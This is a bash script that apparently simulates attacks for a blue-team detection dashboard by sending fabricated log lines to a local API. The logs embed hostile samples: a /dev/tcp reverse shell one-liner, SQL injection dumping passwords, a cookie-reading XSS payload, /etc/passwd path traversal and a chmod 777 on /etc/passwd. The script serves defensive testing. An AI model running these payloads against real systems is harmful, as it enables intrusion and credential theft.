#!/bin/bash
# Blue Team Defense System - Attack Simulation Script
# Sends simulated attack logs to the backend API

BACKEND="${BACKEND_URL:-http://localhost:4000}"
AGENT_ID="${AGENT_ID:-sim-agent-01}"

echo "🎯 Starting attack simulation against $BACKEND"
echo "   Agent: $AGENT_ID"
echo ""

send_log() {
  local source=$1
  local log=$2
  curl -s -X POST "$BACKEND/api/logs" \
    -H "Content-Type: application/json" \
    -d "{\"agent_id\":\"$AGENT_ID\",\"source\":\"$source\",\"raw_log\":\"$log\"}" > /dev/null
}

# ─── SSH Brute Force ───────────────────────────────────────────────────────────
echo "🔨 Simulating SSH Brute Force from 192.168.1.100..."
for i in $(seq 1 8); do
  send_log "auth" "Apr  8 10:0$i:00 server sshd[1234]: Failed password for root from 192.168.1.100 port 4444$i ssh2"
  sleep 0.2
done
echo "   Done"

# ─── Suspicious Root Login ─────────────────────────────────────────────────────
echo "🔑 Simulating suspicious root login from 10.0.0.55..."
send_log "auth" "Apr  8 10:05:00 server sshd[1235]: Accepted password for root from 10.0.0.55 port 22 ssh2"
echo "   Done"

# ─── Privilege Escalation ──────────────────────────────────────────────────────
echo "⬆️  Simulating privilege escalation..."
send_log "auth" "Apr  8 10:06:00 server sudo: hacker : TTY=pts/0 ; PWD=/home/hacker ; USER=root ; COMMAND=/bin/bash"
send_log "auth" "Apr  8 10:06:10 server sudo: hacker : TTY=pts/0 ; PWD=/home/hacker ; USER=root ; COMMAND=chmod 777 /etc/passwd"
echo "   Done"

# ─── SQL Injection ─────────────────────────────────────────────────────────────
echo "💉 Simulating SQL Injection from 203.0.113.42..."
send_log "web" "203.0.113.42 - - [08/Apr/2026:10:07:00 +0000] \"GET /search?q=1'+UNION+SELECT+username,password+FROM+users-- HTTP/1.1\" 200 512"
send_log "web" "203.0.113.42 - - [08/Apr/2026:10:07:01 +0000] \"POST /login HTTP/1.1\" 200 128"
echo "   Done"

# ─── XSS Attack ───────────────────────────────────────────────────────────────
echo "🕷️  Simulating XSS attack from 198.51.100.7..."
send_log "web" "198.51.100.7 - - [08/Apr/2026:10:08:00 +0000] \"GET /comment?text=<script>document.cookie</script> HTTP/1.1\" 200 256"
echo "   Done"

# ─── DoS Flood ────────────────────────────────────────────────────────────────
echo "🌊 Simulating DoS flood from 172.16.0.99 (100 requests)..."
for i in $(seq 1 100); do
  send_log "web" "172.16.0.99 - - [08/Apr/2026:10:09:00 +0000] \"GET / HTTP/1.1\" 200 1024"
done
echo "   Done"

# ─── Reverse Shell ────────────────────────────────────────────────────────────
echo "🐚 Simulating reverse shell attempt..."
send_log "system" "Apr  8 10:10:00 server kernel: bash -i >& /dev/tcp/192.168.1.200/4444 0>&1"
echo "   Done"

# ─── Path Traversal ───────────────────────────────────────────────────────────
echo "📁 Simulating path traversal from 10.10.10.10..."
send_log "web" "10.10.10.10 - - [08/Apr/2026:10:11:00 +0000] \"GET /download?file=../../../../etc/passwd HTTP/1.1\" 200 1024"
echo "   Done"

echo ""
echo "✅ Simulation complete. Check the dashboard at http://localhost:3000"
